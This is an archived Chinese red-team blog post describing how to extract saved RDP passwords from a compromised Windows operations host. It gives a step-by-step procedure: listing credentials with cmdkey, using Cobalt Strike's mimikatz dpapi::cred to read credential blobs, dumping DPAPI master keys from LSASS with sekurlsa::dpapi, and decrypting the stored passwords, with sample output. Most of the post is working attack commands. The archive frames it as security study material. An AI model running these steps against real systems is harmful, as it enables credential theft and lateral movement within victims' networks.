---
title: 获取远程主机保存的RDP凭据密码
author: Sp4ce
blog_name: Sp4ce's Blog
blog_url: https://0x20h.com/
source_url: https://0x20h.com/p/bf1f.html
published_at: '2020-01-13'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 内网渗透
- 日常
summary: 拿下一台运维机，上了个CS，发现曾经连接过几台服务器并且保存了凭据，网上查了圈发现CS不支持交互式mimikatz，记录下获取远程主机RDP凭据。
license: 版权归原作者所有
content_hash: sha256:7a7a1ea3f30a556de469bb93fb2f0f092ac8d5e229ab082b309517c8e0cf0264
---

> **原文标题**：获取远程主机保存的RDP凭据密码
> **作者 / 博客**：Sp4ce（[Sp4ce's Blog](https://0x20h.com/)）
> **原文链接**：<https://0x20h.com/p/bf1f.html>
> **发布日期**：2020-01-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

拿下一台运维机，上了个CS，发现曾经连接过几台服务器并且保存了凭据，网上查了圈发现CS不支持交互式mimikatz，记录下获取远程主机RDP凭据。

Windows保存RDP凭据的目录是`C:\Users\用户名\AppData\Local\Microsoft\Credentials`

可通过命令行获取，执行: `cmdkey /list`或`powerpick Get-ChildItem C:\Users\rasta_mouse\AppData\Local\Microsoft\Credentials\ -Force`
**注意:`cmdkey /list`命令务必在Session会话下执行，system下执行无结果。**

![image-20200113145947805](./images/01.webp)

使用`cobalt strike`中的`mimikatz`可以获取一部分接下来要用到的`masterkey`和`pbData`

`mimikatz dpapi::cred /in:C:\Users\USERNAME\AppData\Local\Microsoft\Credentials\SESSIONID`

输出应类似

```
**BLOB**
  dwVersion          : 00000001 - 1
  guidProvider       : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
  dwMasterKeyVersion : 00000001 - 1
  guidMasterKey      : {0785cf41-0f53-4be7-bc8b-6cb33b4bb102}
  dwFlags            : 20000000 - 536870912 (system ; )
  dwDescriptionLen   : 00000012 - 18
  szDescription      : 本地凭据数据

  algCrypt           : 00006610 - 26128 (CALG_AES_256)
  dwAlgCryptLen      : 00000100 - 256
  dwSaltLen          : 00000020 - 32
  pbSalt             : 726d845b8a4eba29875****10659ec2d5e210a48f
  dwHmacKeyLen       : 00000000 - 0
  pbHmackKey         :
  algHash            : 0000800e - 32782 (CALG_SHA_512)
  dwAlgHashLen       : 00000200 - 512
  dwHmac2KeyLen      : 00000020 - 32
  pbHmack2Key        : cda4760ed3fb1c7874****28973f5b5b403fe31f233
  dwDataLen          : 000000c0 - 192
  pbData             : d268f81c64a3867cd7e96d99578295ea55a47fcaad5f7dd6678989117fc565906cc5a8bfd37137171302b34611ba5****e0b94ae399f9883cf80050f0972693d72b35a9a90918a06d
  dwSignLen          : 00000040 - 64
  pbSign             : 63239d3169c99fd82404c0e230****37504cfa332bea4dca0655
```

需要关注的是`guidMasterKey`、`pbData`，`pbData`是我们要解密的数据，`guidMasterKey`是解密所需要的密钥。这里LSASS已经在其缓存中存有这个`key` 因此我们可以使用`SeDebugPrivilege`获取。

```
beacon> mimikatz !sekurlsa::dpapi
```

```
mimikatz !sekurlsa::dpapi

[00000001]
* GUID      :	{0785cf41-0f53-4be7-bc8b-6cb33b4bb102}
* Time      :	2020/1/3 8:05:02
* MasterKey :	02b598c2252fa5d8f7fcd***7737644186223f44cb7d958148
* sha1(key) :	3e6dc57a0fe****a902cfaf617b1322
[00000002]
* GUID      :	{edcb491a-91d7-4d98-a714-8bc60254179f}
* Time      :	2020/1/3 8:05:02
* MasterKey :	c17a4aa87e9848e9f46c8ca81330***79381103f4137d3d97fe202
* sha1(key) :	5e1b3eb1152d3****6d3d6f90aaeb
```

然后将凭据保存到本地，执行

`mimikatz "dpapi::cred /in:C:\Users\USERNAME\Desktop\test\SESSION /masterkey:对应的GUID key"`

![image-20200113151254629](./images/02.webp)
